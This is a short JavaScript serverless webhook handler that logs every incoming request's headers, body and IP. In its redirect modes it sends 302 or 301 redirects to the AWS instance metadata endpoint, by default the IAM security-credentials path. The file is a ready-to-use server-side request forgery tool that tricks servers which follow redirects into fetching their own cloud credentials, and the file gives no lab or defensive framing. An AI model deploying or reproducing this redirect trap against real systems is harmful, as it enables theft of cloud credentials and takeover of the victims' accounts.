const fs = require('fs');
const path = require('path');

export default function handler(req, res) {
  const mode = req.query.mode || 'log';
  const ts = new Date().toISOString();

  const entry = {
    timestamp: ts,
    method: req.method,
    url: req.url,
    headers: req.headers,
    query: req.query,
    body: req.body,
    ip: req.headers['x-forwarded-for'] || req.headers['x-real-ip'] || 'unknown',
  };

  console.log('=== WEBHOOK RECEIVED ===');
  console.log(JSON.stringify(entry, null, 2));

  if (mode === 'redirect') {
    const target = req.query.target || 'http://169.254.169.254/latest/meta-data/iam/security-credentials/';
    console.log(`REDIRECTING TO: ${target}`);
    res.writeHead(302, { Location: target });
    res.end();
    return;
  }

  if (mode === 'redirect301') {
    const target = req.query.target || 'http://169.254.169.254/latest/meta-data/';
    console.log(`301 REDIRECTING TO: ${target}`);
    res.writeHead(301, { Location: target });
    res.end();
    return;
  }

  res.status(200).json({ received: true, timestamp: ts, mode });
}
